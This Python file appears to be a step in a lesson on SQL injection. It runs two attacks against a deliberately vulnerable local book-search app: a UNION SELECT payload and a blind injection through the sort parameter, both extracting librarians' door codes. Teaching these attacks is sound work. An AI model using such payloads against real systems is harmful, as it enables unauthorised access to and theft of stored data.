"""Step 2: DO NOT USE IN PRODUCTION. Two attacks against the search of step 1."""

from fastapi.testclient import TestClient

from lessons.lesson_63_injection.step1_works import app


def steal_directly(client: TestClient) -> list[str]:
    """End the text early with a quote, and continue with a question of our own."""
    word = "zzz' UNION SELECT name || ' has the code ' || door_code FROM librarians --"
    return client.get("/books", params={"word": word}).json()


def steal_by_sorting(client: TestClient) -> str:
    """The answer never shows the code. But the order of the books tells it."""
    small_first = client.get("/books", params={"sort": "pages"}).json()
    code = ""
    for place in range(1, 5):
        for digit in "0123456789":
            guess = (
                f"(SELECT substr(door_code, {place}, 1) = '{digit}' FROM librarians)"
            )
            sort = f"CASE WHEN {guess} THEN pages ELSE -pages END"
            answer = client.get("/books", params={"sort": sort})
            if answer.status_code == 200 and answer.json() == small_first:
                code += digit
                break
    return code


if __name__ == "__main__":
    client = TestClient(app)
    print("directly:  ", steal_directly(client))
    print("by sorting:", steal_by_sorting(client))
